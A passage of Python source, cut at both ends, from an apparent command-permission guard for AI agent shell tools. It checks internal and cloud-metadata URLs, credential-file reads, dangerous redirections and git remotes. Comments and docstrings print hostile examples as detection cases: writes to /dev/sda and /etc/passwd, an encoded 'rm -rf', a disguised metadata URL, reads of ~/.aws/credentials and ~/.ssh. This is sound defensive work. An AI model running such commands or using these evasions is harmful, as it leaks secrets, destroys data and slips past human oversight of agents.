                # one, and before an IPv6 zone is dropped
                return _UNREADABLE_HOST
            name = form.strip().lower().rstrip(".")
            if name.startswith("[") and name.endswith("]"):
                name = name[1:-1]
            if ":" in name:
                name = name.split("%", 1)[0]
            if not name or name in allowed:
                continue
            if name in _METADATA_HOSTNAMES:
                return "cloud-metadata"
            if name == "localhost" or name.endswith(".localhost"):
                return "loopback"
            # (1.2.1) every reading a client may take: WHATWG's (`0x`) and the all-decimal
            # one of a leading zero (`010.0.0.1`) beside inet_aton's
            # each reading is judged unless the address itself is allowed; a bracketed host
            # no reading parses is unreadable
            literals = _literal_ips(name)
            if not literals:
                if form.strip().startswith("["):
                    return _UNREADABLE_HOST
                continue
            first_allowed = str(literals[0][0]) in allowed
            if not first_allowed and _CANONICAL_METADATA_IPS.intersection(
                _transition_candidates(name)
            ):
                return "cloud-metadata"  # IPv4-mapped, 6to4, Teredo and NAT64 forms included
            for address, _encoding in literals:
                if str(address) in allowed:
                    continue
                blocked = _blocked_reason(address)
                if blocked is not None:
                    return _HOST_LABELS.get(blocked[0], "internal")
    except (ValueError, UnicodeError):
        return _UNREADABLE_HOST
    return None


#: Options with which a network client reads its URLs from a file or stdin the policy does
#: not see: curl's ``-K`` / ``--config``, wget's and aria2c's ``-i`` / ``--input-file``.
_URL_FILES = {
    "curl": ("-K", "--config"),
    "wget": ("-i", "--input-file", "--config"),
    "wget2": ("-i", "--input-file", "--config"),
    "aria2c": ("-i", "--input-file", "--conf-path"),
}
#: wgetrc commands (``wget -e input=FILE``) that read URLs or settings from a file.
_WGETRC_FILES = frozenset({"input", "config", "base"})
_HELD_HOST = "$"


#: Options whose value is a host for a program that is not otherwise a network client:
#: ``openssl s_client -connect host:port``.
_HOST_OPTIONS: dict[str, tuple[str, ...]] = {"openssl": ("-connect", "-proxy", "-host")}


def _host_words(argv: list[str], dollar: set[str]) -> list[str]:
    """Each host one command names: after each ``://``, and for a network client (named
    anywhere in the words, so ``command curl`` and ``/opt/x/bin/curl`` count) each bare host.
    :data:`_HELD_HOST` stands for one it reads from a file, or from a word that is wholly a
    value the shell decides (``curl $URL``; ``-H "Authorization: Bearer $TOKEN"`` is not)."""
    found: list[str] = []
    # A program the shell names only when it runs (`$C`, `/usr/bin/cur?`) may be a client.
    undecided = bool(_UNDECIDED_TARGET & set(argv[0]))
    client = (
        0
        if undecided
        else next((i for i, word in enumerate(argv) if _client(word) is not None), None)
    )
    for word in argv[1 : len(argv) if client is None else client]:
        found += _url_hosts(word)
    options = _HOST_OPTIONS.get(_program(argv[0]), ())
    for index, word in enumerate(argv[1:], start=1):
        name, eq, value = word.partition("=")
        if name in options:
            found += _bare_hosts(
                value if eq else (argv[index + 1] if index + 1 < len(argv) else "")
            )
    if _program(argv[0]) == "openssl" and "s_client" in argv:
        # `openssl s_client HOST:PORT` (OpenSSL 3): each word after it may be the host
        for word in argv[argv.index("s_client") + 1 :]:
            found += [] if word.startswith("-") else _bare_hosts(word)
    if client is None:
        return found
    program = _client(argv[client]) or posixpath.basename(argv[client])
    numeric = _NUMERIC_OPTIONS.get(program, frozenset())
    url_files = _URL_FILES.get(program, ())
    skip_value = False
    words = argv[client + 1 :]
    for index, word in enumerate(words):
        found += _url_hosts(word)
        if skip_value:
            skip_value = False
            continue
        name = word.partition("=")[0] if word.startswith("--") else word[:2]
        if word.startswith("-") and name in url_files:
            found.append(_HELD_HOST)
        url_value = word.partition("=")[2] if "=" in word else "".join(words[index + 1 : index + 2])
        if word.startswith("--expand-") or (name == "--url" and url_value.startswith("@")):
            found.append(_HELD_HOST)  # curl builds the URL from --variable, or reads a file
        if name in ("-e", "--execute") and program in ("wget", "wget2"):
            command = (url_value if word.startswith("--") else word[2:] or url_value).partition("=")
            if command[0].strip().lower().replace("_", "") in _WGETRC_FILES:
                found.append(_HELD_HOST)
        if "$" in word and ("//" in word or ":\\" in word):
            found.append(_HELD_HOST)  # `http$S//host`: the shell writes part of the URL
        if word in dollar and word.startswith("$"):
            found.append(_HELD_HOST)  # the whole URL or host is a value: `curl $URL`
        if word.startswith("--"):
            _, eq, value = word.partition("=")
            skip_value = not eq and name in numeric
            if eq and name not in numeric:
                found += _bare_hosts(value)
        elif word.startswith("-") and len(word) > 1:
            skip_value = len(word) == 2 and word in numeric
            if len(word) > 2 and word[:2] not in numeric:
                for tail in _cluster_tails(word):  # `-sx10.0.0.5:3128`: -x after -s
                    found += _bare_hosts(tail)
        else:
            found += _bare_hosts(word)
    return found


def _url_variants(words: list[str], walk: _Walk) -> list[list[str] | None]:
    """``words`` with each one that bash decodes (``$'...'``) or that holds a variable the
    line gives a value put in, one word at a time; None for a word whose forms the check
    does not follow, when a client reads it or it holds a URL (``//``)."""
    out: list[list[str] | None] = []
    client = any(_client(word) is not None for word in words)
    for index, word in enumerate(words):
        forms: list[str] = []
        forms += walk.meanings.get(word, [])
        if "$" in word and walk.values:
            found = _with_values(word, walk.values, walk.arrays)
            if found is None:
                if client or "//" in word or ":\\" in word:
                    out.append(None)
                continue
            forms += found[1:]
        out += [[*words[:index], form, *words[index + 1 :]] for form in forms if form != word]
        if len(out) > _MAX_VARIANTS:
            return [None]
    return out


def _braced_argvs(argv: list[str], globbed: AbstractSet[str]) -> list[list[str]] | None:
    """``argv`` as the shell makes its unquoted brace words (1.3.2: each word that changes
    is its expansions, in order), when that changes it; None past
    :data:`_MAX_EXPANSIONS` (the walk then holds a writer's target). A word past
    :data:`_MAX_GLOB` stays as written, a brace word the write check holds."""
    if not any(word in globbed and "{" in word for word in argv):
        return []
    out: list[str] = []
    for word in argv:
        forms = (
            _ordered_expansions(word, [_MAX_EXPANSIONS])
            if word in globbed and "{" in word and len(word) <= _MAX_GLOB
            else [word]
        )
        if forms is None:
            return None
        out += forms
    return [out] if out != argv else []


def _ordered_expansions(word: str, budget: list[int]) -> list[str] | None:
    """``word``'s brace expansions in the order bash gives them as words (1.3.2), or None
    past ``budget`` (:data:`_MAX_EXPANSIONS` forms in all)."""
    found = _first_brace(word)
    if found is None:
        budget[0] -= 1
        return [word] if budget[0] >= 0 else None
    start, end, alternatives = found
    out: list[str] = []
    for alternative in alternatives:
        forms = _ordered_expansions(word[:start] + alternative + word[end + 1 :], budget)
        if forms is None:
            return None
        out += forms
    return out


def _array_program(argv: list[str], arrays: AbstractSet[str]) -> bool:
    """Whether ``argv``'s program word expands an array the line gives (1.3.2): its values
    are not read, so the program and its words are not known."""
    if not argv or "$" not in argv[0]:
        return False
    return any(name in arrays for name in re.findall(r"\$\{?#?!?([A-Za-z_][A-Za-z0-9_]*)", argv[0]))


def _brace_words(argv: list[str], globbed: AbstractSet[str]) -> list[str] | None:
    """``argv`` with each word the shell brace-expands that holds a URL made into its
    expansions (``http://169.254.169.25{4,}/`` names ``169.254.169.254``); None past
    :data:`_MAX_EXPANSIONS`."""
    out: list[str] = []
    for word in argv:
        if word in globbed and "{" in word and "://" in word:
            forms = _brace_expansions(word) if len(word) <= _MAX_GLOB else None
            if forms is None:
                return None
            out += forms
        else:
            out.append(word)
    return out


def _value_hosts(values: Mapping[str, list[str]]) -> list[str]:
    """The hosts in the values the line gives its variables: every ``://`` host, and a
    proxy variable's bare host (``http_proxy=10.0.0.5:3128``, ``ALL_PROXY=...``), which
    curl and wget connect through."""
    found: list[str] = []
    for name, assigned in values.items():
        for value in assigned:
            found += _url_hosts(value)
            if name.lower().endswith("_proxy"):
                found += _bare_hosts(value)
    return found


# ---------------------------------------------------------------------------------- rules


@dataclass(frozen=True)
class _Rule:
    text: str
    words: tuple[str, ...]
    anywhere: tuple[str, ...]

    @classmethod
    def parse(cls, text: str) -> _Rule:
        try:
            parts = shlex.split(text)
        except ValueError as exc:
            raise ValueError(f"shell rule {text!r} cannot be split into words: {exc}") from exc
        if not parts or parts[0].startswith(("-", "+")):
            raise ValueError(f"shell rule {text!r} must start with a program name")
        cut = next((i for i, part in enumerate(parts) if part.startswith(("-", "+"))), len(parts))
        if any(not part.startswith(("-", "+")) for part in parts[cut:]):
            raise ValueError(f"shell rule {text!r} puts a word after an option")
        return cls(text, tuple(parts[:cut]), tuple(parts[cut:]))

    def names(self, options: Iterable[str]) -> bool:
        """Whether every one of ``options`` matches one of the rule's option parts."""
        return all(
            any(fnmatch.fnmatchcase(option, part) for part in self.anywhere) for option in options
        )

    def matches(self, argv: list[str], *, anywhere: bool) -> bool:
        return self._first_start(argv, anywhere=anywhere) is not None

    def matched_program(self, argv: list[str]) -> str | None:
        """The program a match anywhere in ``argv`` starts at, or None for no match."""
        start = self._first_start(argv, anywhere=True)
        return None if start is None else _program(argv[start])

    def _first_start(self, argv: list[str], *, anywhere: bool) -> int | None:
        """The first place in ``argv`` the rule matches at (only 0 unless ``anywhere``), or
        None. At a later place a ``git`` loses its global options first
        (:func:`_git_globals`). Linear since 1.2.1: each option part's last match is
        found once, so the rest of the line is not read again at every place (an ask rule
        ``* --force`` took 36 s over 16,000 words)."""
        size = len(argv)
        last: list[int] | None = None  # per option part, the last index a word matches it
        ends: dict[int, int] = {}  # where each run of git's global options ends
        for start in range(size) if anywhere else range(min(1, size)):
            # where words 1.. of the rule are read: after git's global options at a later
            # place, and straight after the program otherwise. A later git's options are read
            # whatever the rule names, as before 1.2.1, so one git refuses (raises) for
            # (`strace git -c alias.x='!...' x`) still refuses the line.
            first = start + 1
            if start and _program(argv[start]) == "git":
                first = _git_globals(argv, start, ends)[0]
            if not fnmatch.fnmatchcase(_program(argv[start]), self.words[0]):
                continue
            if size - first < len(self.words) - 1:
                continue
            if not all(
                fnmatch.fnmatchcase(argv[first + offset], rule)
                for offset, rule in enumerate(self.words[1:])
            ):
                continue
            rest = first + len(self.words) - 1
            if self.anywhere:
                if last is None:
                    last = [
                        next(
                            (
                                i
                                for i in range(size - 1, -1, -1)
                                if fnmatch.fnmatchcase(argv[i], part)
                            ),
                            -1,
                        )
                        for part in self.anywhere
                    ]
                if any(found < rest for found in last):
                    continue
            return start
        return None


# --------------------------------------------------------------------------------- policy


@dataclass(frozen=True)
class ShellCommandDecision:
    """The policy's verdict on one shell command.

    Attributes:
        verdict: ``allow``, ``ask`` or ``deny``.
        argument: The argument the command came from.
        program: The program the deciding rule (or default) matched, for messages.
        rule: The deciding rule's text, ``default``, ``unanalyzable``,
            ``quantum_vulnerable`` (0.11.0) or ``git_remotes`` (0.18.3).
        detail: Why, in words safe to show the model (it names no deny rule).
    """

    verdict: ShellVerdict
    argument: str
    program: str
    rule: str
    detail: str


@dataclass(frozen=True)
class ShellCommandPolicy:
    """Allow, ask and deny rules for the commands an agent shell tool runs.

    Attributes:
        allow: Rules whose match lets an innermost command run.
        ask: Rules whose match anywhere in the line escalates to the approver.
        deny: Rules whose match anywhere in the line refuses it.
        default: What an innermost command no allow rule matches gets.
        command_args: The arguments that hold the command: a string is a shell line, a
            list of strings one command's argv.
        tools: Tool-name globs the policy applies to; empty applies it to every tool that
            has one of ``command_args``.
        redirect_deny: Globs of paths a redirection may not write to (``> /dev/sda``,
            ``>> /etc/passwd``, ``> .git/hooks/pre-commit``), checked after the deny rules
            and whatever ``default`` is.
            A target the shell decides when it runs (a ``$`` value, a glob, ``~user``) is
            asked about when the policy has an ask rule, else denied (with ``default="deny"``
            a ``$`` one is denied either way: no allow rule admits an expanded line). ``()``
            turns the redirection check off, the unknown-target refusal included.
        redirect_allow: Globs under ``redirect_deny`` a redirection may still write to
            (``/dev/null``, the process's own streams).
        quantum_vulnerable: ``"ask"`` or ``"deny"`` a command that generates a classical
            (Shor-breakable) key or makes ssh negotiate a classical key exchange
            (``ssh-keygen -t rsa``, ``openssl genrsa``, ``ssh -o KexAlgorithms=...``), or one
            whose algorithm the shell decides; None (the default) reads nothing (0.11.0).
            Checked after the deny rules and the redirection check; ``"ask"`` asks even
            about a command an allow rule admits. OpenSSH's and OpenSSL's defaults are
            classical, so a key generated without naming a post-quantum algorithm counts.
        git_remotes: Globs of the remote names, URLs and paths a git command may name as
            the repository it pushes to, fetches from, pulls from, clones or lists, or as a
            remote it adds, renames or points elsewhere (``git remote add``, ``set-url``,
            ``submodule add``); ``git config`` writing a key that routes git (``remote.*``,
            ``url.*``, ``branch.*.pushRemote``, ``alias.*``, ``include.*``) is denied while
            it is set. None (the default) reads nothing (0.18.3). Checked after the deny
            rules and the redirection check; a refusal is rule ``git_remotes``. A word the
            shell decides at or before the repository, an option git's own table for that
            subcommand does not list, and xargs input are denied too. A command naming no
            repository (``git push``) is left to the other rules.
        read_deny: Globs (``*`` crosses ``/``, matched whatever the case) of the paths a
            command may not read (0.21.0): every word of every command the line runs is read
            as a path it may open (less a copier's destination, an ssh ``-i`` key, a grep's
            pattern and the words of a program that only lists, stats, creates or deletes:
            ``ls``, ``find``, ``rm``, ``chmod``...), and so is each ``<`` redirection. The
            default holds credential, key and env files, the agent configuration that
            carries secrets (``~/.claude/settings.json``, ``~/.claude.json``, ``.mcp.json``),
            ``/proc/*/environ``, and the directories above every home (``~``, ``/``). A
            denied path is refused whatever ``default`` and the allow rules say. What the
            shell decides when it runs is asked about when the policy can ask (an ask rule,
            or ``default="ask"``), else denied: a ``$X`` the line gives no value in a file
            reader's words (``cat "$F"``; other programs' ``$`` words are matched as
            written), a computed form of a value it gives, a glob past the check's limits
            or in a line that changes how globs expand, a ``cd "$DIR"`` before a relative
            path, a file reader ``xargs`` or ``parallel`` hands paths it does not spell out
            (``ls | xargs cat``), and an ``xargs -I`` / ``find -exec`` replace string inside
            a longer word. ``()`` turns it off.
        read_allow: Globs under ``read_deny`` a command may still read, matched with their
            case: ``.env.example``, ``.env.sample``, ``.env.template`` and public keys
            (``.ssh/*.pub``) by default.
        internal_urls: ``"deny"`` (the default) or ``"ask"`` a command naming a URL (any
            ``scheme://``) or, for a network client (curl, wget, httpie, nc, telnet, socat),
            a bare host whose address is internal by ``SSRFEgressGuard``'s predicate:
            cloud metadata (by address in every encoding, or by name), loopback and
            ``localhost``, link-local, private, carrier-grade NAT, multicast, reserved
            (0.21.0). A host name is not looked up. None reads nothing.
        allow_internal_hosts: Hosts (names or addresses, any case) ``internal_urls`` admits;
            an address matches in any encoding. ``shell_command_defaults()`` admits
            loopback, which stays asked about as ``curl`` is.
    """

    allow: tuple[str, ...] = ()
    ask: tuple[str, ...] = ()
    deny: tuple[str, ...] = ()
    default: ShellVerdict = "deny"
    command_args: tuple[str, ...] = ("command", "cmd")
    tools: tuple[str, ...] = ()
    redirect_deny: tuple[str, ...] = _DEFAULT_REDIRECT_DENY
    redirect_allow: tuple[str, ...] = _DEFAULT_REDIRECT_ALLOW
    quantum_vulnerable: Literal["ask", "deny"] | None = None
    git_remotes: tuple[str, ...] | None = None
    read_deny: tuple[str, ...] = _DEFAULT_READ_DENY
    read_allow: tuple[str, ...] = _DEFAULT_READ_ALLOW
    internal_urls: Literal["ask", "deny"] | None = "deny"
    allow_internal_hosts: tuple[str, ...] = ()
    _rules: dict[str, tuple[_Rule, ...]] = field(
        default_factory=dict, init=False, repr=False, compare=False
    )
    _hosts: frozenset[str] = field(default=frozenset(), init=False, repr=False, compare=False)
    _holders: tuple[str, ...] = field(default=(), init=False, repr=False, compare=False)
    _proc: bool = field(default=False, init=False, repr=False, compare=False)
    _denied: re.Pattern[str] = field(default=_NOTHING, init=False, repr=False, compare=False)
    _allowed: re.Pattern[str] = field(default=_NOTHING, init=False, repr=False, compare=False)
    _write_lower: re.Pattern[str] = field(default=_NOTHING, init=False, repr=False, compare=False)
    _write_folded: re.Pattern[str] = field(default=_NOTHING, init=False, repr=False, compare=False)
    _write_allowed: re.Pattern[str] = field(default=_NOTHING, init=False, repr=False, compare=False)
    _literal_allow: frozenset[str] = field(
        default=frozenset(), init=False, repr=False, compare=False
    )

    def __post_init__(self) -> None:
        """Parse the rules and check the settings.

        Raises:
            ValueError: A rule that does not parse, an unknown ``default``,
                ``quantum_vulnerable`` or ``internal_urls``, or a name collection given as one
                string.
        """
        for name in (
            *("allow", "ask", "deny", "command_args", "tools"),
            *("redirect_deny", "redirect_allow", "read_deny", "read_allow"),
            "allow_internal_hosts",
        ):
            value = getattr(self, name)
            if isinstance(value, str) or not all(isinstance(item, str) for item in value):
                raise ValueError(f"ShellCommandPolicy.{name} takes a tuple of strings")
            object.__setattr__(self, name, tuple(value))
        if self.default not in _RANK:
            raise ValueError("ShellCommandPolicy.default must be allow, ask or deny")
        if self.quantum_vulnerable is not None and self.quantum_vulnerable not in ("ask", "deny"):
            raise ValueError("ShellCommandPolicy.quantum_vulnerable must be None, ask or deny")
        if self.internal_urls is not None and self.internal_urls not in ("ask", "deny"):
            raise ValueError("ShellCommandPolicy.internal_urls must be None, ask or deny")
        hosts = (host.strip().lower().strip("[]").rstrip(".") for host in self.allow_internal_hosts)
        object.__setattr__(self, "_hosts", frozenset(hosts))
        object.__setattr__(self, "_holders", _holding_directories(self.read_deny))
        # A process's own /proc directory holds its environ (`rg KEY /proc/self`).
        proc = any(glob.casefold().startswith("/proc/*/") for glob in self.read_deny)
        object.__setattr__(self, "_proc", proc)
        object.__setattr__(
            self, "_denied", _one_pattern(glob.casefold() for glob in self.read_deny)
        )
        object.__setattr__(self, "_allowed", _one_pattern(self.read_allow))
        # (1.3.2) the redirect check's globs, each matched in one call
        lower = _one_pattern(glob.lower() for glob in self.redirect_deny)
        object.__setattr__(self, "_write_lower", lower)
        folded = _one_pattern(glob.casefold() for glob in self.redirect_deny)
        object.__setattr__(self, "_write_folded", folded)
        object.__setattr__(self, "_write_allowed", _one_pattern(self.redirect_allow))
        literal = frozenset(g for g in self.redirect_allow if not _GLOB & set(g))
        object.__setattr__(self, "_literal_allow", literal)
        if self.git_remotes is not None:
            remotes = self.git_remotes
            if isinstance(remotes, str) or not all(isinstance(item, str) for item in remotes):
                raise ValueError("ShellCommandPolicy.git_remotes takes None or a tuple of strings")
            object.__setattr__(self, "git_remotes", tuple(remotes))
        for kind in ("allow", "ask", "deny"):
            self._rules[kind] = tuple(_Rule.parse(text) for text in getattr(self, kind))

    def applies_to(self, tool_name: str) -> bool:
        return not self.tools or any(fnmatch.fnmatchcase(tool_name, p) for p in self.tools)

    def canonical(self) -> dict[str, object]:
        """The fields a policy digest covers. ``quantum_vulnerable`` and ``git_remotes`` only
        when they are set, so a policy that leaves them None keeps the digest it had before
        0.11.0 and 0.18.3; ``read_deny``, ``read_allow``, ``internal_urls`` and
        ``allow_internal_hosts`` (0.21.0) only when they differ from their defaults, so a
        policy that keeps them keeps its digest too."""
        canonical: dict[str, object] = {
            "allow": list(self.allow),
            "ask": list(self.ask),
            "deny": list(self.deny),
            "default": self.default,
            "command_args": list(self.command_args),
            "tools": list(self.tools),
            "redirect_deny": list(self.redirect_deny),
            "redirect_allow": list(self.redirect_allow),
        }
        if self.quantum_vulnerable is not None:
            canonical["quantum_vulnerable"] = self.quantum_vulnerable
        if self.git_remotes is not None:
            canonical["git_remotes"] = list(self.git_remotes)
        if self.read_deny != _DEFAULT_READ_DENY:
            canonical["read_deny"] = list(self.read_deny)
        if self.read_allow != _DEFAULT_READ_ALLOW:
            canonical["read_allow"] = list(self.read_allow)
        if self.internal_urls != "deny":
            canonical["internal_urls"] = self.internal_urls
        if self.allow_internal_hosts:
            canonical["allow_internal_hosts"] = list(self.allow_internal_hosts)
        return canonical

    def evaluate(self, arguments: Mapping[str, Any]) -> ShellCommandDecision | None:
        """The verdict on the call's command arguments; None when it carries none."""
        decisions = [
            self.decide(arguments[name], argument=name)
            for name in self.command_args
            if name in arguments and arguments[name] is not None
        ]
        if not decisions:
            return None
        return max(decisions, key=lambda decision: _RANK[decision.verdict])

    def decide(self, command: Any, *, argument: str = "command") -> ShellCommandDecision:
        """The verdict on one command: a shell line, or one command's argv.

        Since 1.2.0 a line holding a ``$'...'`` or ``$"..."`` word is judged twice, as
        written and with each such word read as bash gives it (``$'\\x72m' -rf /tmp/x`` is
        ``rm -rf /tmp/x``), and the worse verdict stands: the second reading only adds
        refusals. It keys on the word as written, so a plain ``$rm`` on a line that also
        holds ``$"rm"`` reads as ``rm`` there too, which the first reading never does.
        """
        return self._decide(command, argument, 0, _budget(command))

    def _decide(
        self, command: Any, argument: str, depth: int, budget: list[int], fed: bool = False
    ) -> ShellCommandDecision:
        """:meth:`decide`, with the commands su and runuser run judged on their own
        (1.2.0): each is a further reading whose worse verdict stands, as the second
        reading's does. ``fed`` (1.2.1): the command that runs this one was on a line with a
        pipe or an input redirection, whose stdin this one inherits."""
        try:
            walk = _Walk.of(command, stdin_fed=fed)
            decision = self._judge(walk, argument)
            readings = [walk]
            modes = _further_readings(walk)
            for mode in modes:
                if decision.verdict == "deny":
                    break
                meant_walk = _Walk.of(command, decode=mode, stdin_fed=fed)
                readings.append(meant_walk)
                if meant_walk.zsh_differs and 2 not in modes:
                    modes.append(2)  # a word only this reading decodes reads two ways
                _schedule_alias(modes, mode, meant_walk)  # `$'/bin//rm'`: an alias once decoded
                decision = _worse(decision, self._judge(meant_walk, argument))
            decision = self._known(readings, decision, argument, depth, budget, fed)
            inner_fed = any(reading.stdin_fed for reading in readings)
            for inner in _su_commands(readings) if decision.verdict != "deny" else []:
                _charge(budget, inner)
                if depth >= _MAX_DEPTH or min(budget) < 0:
                    raise _Unanalyzable("it nests too many commands to check")
                decision = _worse(
                    decision, self._decide(inner, argument, depth + 1, budget, inner_fed)
                )
                if decision.verdict == "deny":
                    break
            return decision
        except _Unanalyzable as why:
            return ShellCommandDecision(
                "deny", argument, "", "unanalyzable", f"the command cannot be checked: {why}"
            )
        except (ValueError, TypeError, OverflowError, RecursionError, UnicodeError):
            # A shape a reader did not expect (0.21.0): refused, never allowed or raised.
            return ShellCommandDecision(
                "deny",
                argument,
                "",
                "unanalyzable",
                "the command cannot be checked: it cannot be read",
            )

    def _known(
        self,
        readings: list[_Walk],
        decision: ShellCommandDecision,
        argument: str,
        depth: int,
        budget: list[int],
        fed: bool,
    ) -> ShellCommandDecision:
        """``decision`` made worse by what each reading's ``$`` program words surely run
        (1.3.0, :meth:`_Walk.known_argvs`): each command decided as a command of its own,
        with su, further readings and its own values. Every reading is read, since one that
        drops a keyword or a precommand word (``then $X``, ``command $X``) or decodes the
        value (``X=$'rm'``) finds what the first does not. Only the characters count
        against ``budget``: one known command per ``$X`` is the line's own length, and the
        line is refused, never read on, past it."""
        seen: set[tuple[str, ...]] = set()
        for reading in readings:
            for known in reading.known_argvs():
                if decision.verdict == "deny":
                    return decision
                if tuple(known) in seen:
                    continue
                seen.add(tuple(known))
                budget[1] -= _length(known)
                if depth >= _MAX_DEPTH or budget[1] < 0:
                    raise _Unanalyzable("it nests too many commands to check")
                decision = _worse(decision, self._decide(known, argument, depth + 1, budget, fed))
        return decision

    def _judge(self, walk: _Walk, argument: str) -> ShellCommandDecision:
        """Deny rules, then where the command writes, then what it reads and the URLs it
        names (0.21.0), then the source names a writer puts in its destination (1.3.2), then
        ``git_remotes``, then ``quantum_vulnerable``'s deny,
        then ask rules, then the innermost commands (:meth:`_worst`), then what is held
        (an undecided target, an unread script, an undecided read or host, an internal URL
        under ``internal_urls="ask"``, ``quantum_vulnerable``'s ask)."""
        for rule in self._rules["deny"]:
            hit = self._first_match(rule, walk)
            if hit is not None:
                return ShellCommandDecision(
                    "deny", argument, hit, rule.text, f"`{hit}` is not permitted"
                )
        redirect = self._redirect(walk, argument)
        if redirect is not None and redirect.verdict == "deny":
            return redirect
        read_denied, read_held = self._reads(walk, argument)
        if read_denied is not None:
            return read_denied
        url_denied, url_held = self._urls(walk, argument)
        if url_denied is not None:
            return url_denied
        # (1.3.2) a source's name inside a writer's destination: after the reads, so a line
        # whose source is a refused read keeps that reason (`cp -rt /tmp ~/.ssh`)
        joined = self._redirect(walk, argument, joined=True)
        if joined is not None and joined.verdict == "deny":
            return joined
        remote = self._git_remote(walk, argument)
        if remote is not None:
            return remote
        quantum = self._quantum(walk, argument)
        if quantum is not None and quantum.verdict == "deny":
            return quantum
        decision: ShellCommandDecision | None = None
        for rule in self._rules["ask"]:
            hit = self._first_match(rule, walk)
            if hit is not None:
                decision = self._worst(walk, argument, ask=(rule, hit))
                break
        if decision is None:
            decision = self._worst(walk, argument, ask=None)
        # An undecided redirect target, or a script file nobody read: asked about (with an
        # ask rule in the policy), else denied.
        held = [
            d
            for d in (redirect, self._script(walk, argument), read_held, url_held, joined)
            if d is not None
        ]
        if held and decision.verdict != "deny":
            decision = max(held, key=lambda d: _RANK[d.verdict])
        # quantum_vulnerable="ask": at least ask, over an allow rule too.
        if quantum is not None and decision.verdict == "allow":
            return quantum
        return decision

    def _held(self, argument: str, program: str, rule: str, detail: str) -> ShellCommandDecision:
        """What a read or host the shell decides only when it runs gets: asked about when
        the policy can ask (an ask rule, or ``default="ask"``), else denied."""
        verdict: ShellVerdict = "ask" if self._rules["ask"] or self.default == "ask" else "deny"
        return ShellCommandDecision(verdict, argument, program, rule, detail)

    def _reads(
        self, walk: _Walk, argument: str
    ) -> tuple[ShellCommandDecision | None, ShellCommandDecision | None]:
        """The line's reads (0.21.0): a denial of the first path ``read_deny`` names, and
        what is held: a path the line cannot place (more brace expansions or working
        directories than the check follows). ``(None, None)`` with ``read_deny`` empty."""
        if not self.read_deny:
            return None, None
        directories = _working_directories(walk)
        dots = _dot_globbing(walk)
        budget = [_MAX_GLOB_WORK]
        held: ShellCommandDecision | None = None
        feeding = any(
            fed and _program(argv[0]) not in _NON_READERS
            for argv, fed in zip(walk.raw, walk.feeds, strict=True)
        ) or any(_program(word) in _LINE_FEEDERS for argv in walk.raw for word in argv)
        targets: list[tuple[str, str, bool, bool, tuple[int, ...] | None]] = []
        # A ripgrep config the line names may add `-e`: its first operand is then a file.
        grep_pattern = "RIPGREP_CONFIG_PATH" not in walk.assigned
        # The values the line assigns are paths too (RIPGREP_CONFIG_PATH=~/.aws/credentials,
        # PAGER=FILE): a program the variable configures opens them.
        targets += [(name, value, False, False, None) for name, value in walk.assignments]
        handed = _handed_paths_unknown(walk)
        for argv, own, lines, fed, at in zip(
            walk.raw, walk.own, walk.lines, walk.feeds, walk.raw_at, strict=True
        ):
            unread = set(lines)  # each line a word names is walked once: one word is left out
            program = _program(argv[0])
            if _replace_strings_embedded(argv) or (handed and _reader_fed(argv, fed)):
                held = held or self._held(
                    argument,
                    program,
                    "read (undecided path)",
                    f"{_label(program)} reads paths the line hands it from input it does not show",
                )
            operands = _read_operands(argv[:own], feeding=feeding, grep_pattern=grep_pattern)
            for word, split in operands:
                line = _names_a_line(word, lines)
                if line is not None and line in unread:
                    unread.discard(line)
                    continue
                where = _split_place(program, at) if split else at
                targets.append((program, word, split, False, where))
            if feeding and program in ("find", "gfind"):
                targets += [(program, value, False, True, at) for value in _find_patterns(argv)]
        targets += [(read.program, read.target, False, False, read.at) for read in walk.reads]
        if feeding:  # `read X <<< PATH`: a here-string is the line `read` hands on
            for text, where in zip(walk.herestrings, walk.herestring_at, strict=True):
                targets += [("read", w, s, False, where) for w, s in _split_words([text])]
        for program, word, split, pattern, at in targets:
            found = self._word_read(
                word, walk, directories, split=split, dots=dots, pattern=pattern, budget=budget
            )
            if (
                found is None
                # a file reader's word, or one split out of shell text (`eval 'cat $F'`)
                and (program in _FILE_READERS or split)
                and (word in walk.dollar or split)  # `awk '{print $1}'` expands nothing
                # a word split out of shell text is no $'...' word (`eval 'cat $F'`)
                and _unknown_value(word if split else _known_text(word, walk), walk, at)
            ):
                found = ""  # `cat "$F"`: a path only the shell knows
            if found is None:
                continue
            if found != "":
                detail = _READ_DETAIL.format(program=_label(program))
                return ShellCommandDecision(
                    "deny", argument, program, f"read {found}", detail
                ), None
            held = held or self._held(
                argument,
                program,
                "read (undecided path)",
                f"a path {_label(program)} reads is not known until the shell runs it",
            )
        return None, held

    def _word_read(
        self,
        word: str,
        walk: _Walk,
        directories: list[str] | None,
        *,
        split: bool = False,
        dots: bool = False,
        pattern: bool = False,
        budget: list[int] | None = None,
    ) -> str | None:
        """The ``read_deny`` glob a path in ``word`` matches; ``""`` when a path in it cannot
        be placed; None when it names no denied path. ``split``: a shell split the word out
        of shell text, so a wildcard in it may be one. ``pattern``: a ``find -name`` value
        (:meth:`_find_pattern_read`)."""
        held = False
        candidates: list[tuple[str, bool]] = []
        if pattern:
            return self._find_pattern_read(word, budget)
        for text in dict.fromkeys((word, *walk.meanings.get(word, ()))):
            # a file: URL's path is globbed by curl ([a-z], {a,b}) whatever the quoting
            candidates += [(path, True) for path in _file_url_paths(text)]
            for candidate in [] if pattern else _read_candidates(text):
                # `$HOME` is a home, and a value the line gives a variable is read with it in
                # place; any other `$` value is matched as written, so `$X/.env` still meets
                # `*/.env`. A value the shell supplies whole (`cat $F`) is not known here.
                variants = _with_values(candidate, walk.values, walk.arrays)
                if variants is None:
                    held = True
                    continue
                candidates += [(variant, split or variant != candidate) for variant in variants]
        for candidate, unsure in dict.fromkeys(candidates):
            # A value put in, or a word split out of shell text, is globbed when unquoted:
            # read it both as written and as a glob.
            wild = bool(_EXPANDING & set(candidate))
            globbed = wild and (word in walk.globbed or unsure)
            expansions: list[str] | None = [candidate]
            if globbed:
                too_long = len(candidate) > _MAX_GLOB
                expansions = None if too_long else _brace_expansions(candidate)
            if expansions is None:
                held = True
                continue
            modes = (False, True) if globbed and unsure else (globbed,)
            for text in expansions:
                for mode in modes:
                    found = self._path_read(text, mode, directories, dots=dots, budget=budget)
                    if found == "":
                        held = True
                    elif found is not None:
                        return found
        return "" if held else None

    def _find_pattern_read(self, pattern: str, budget: list[int] | None) -> str | None:
        """A ``find -name`` / ``-path`` pattern of a ``find`` that hands paths on: the
        ``read_deny`` glob a name it matches does. Without a wildcard it is read as a path;
        with one, as a glob that matches a leading dot (find's rule), against the entries
        that are a bare file name (``.env``, ``.mcp.json``), so ``-name '*.py'`` passes and
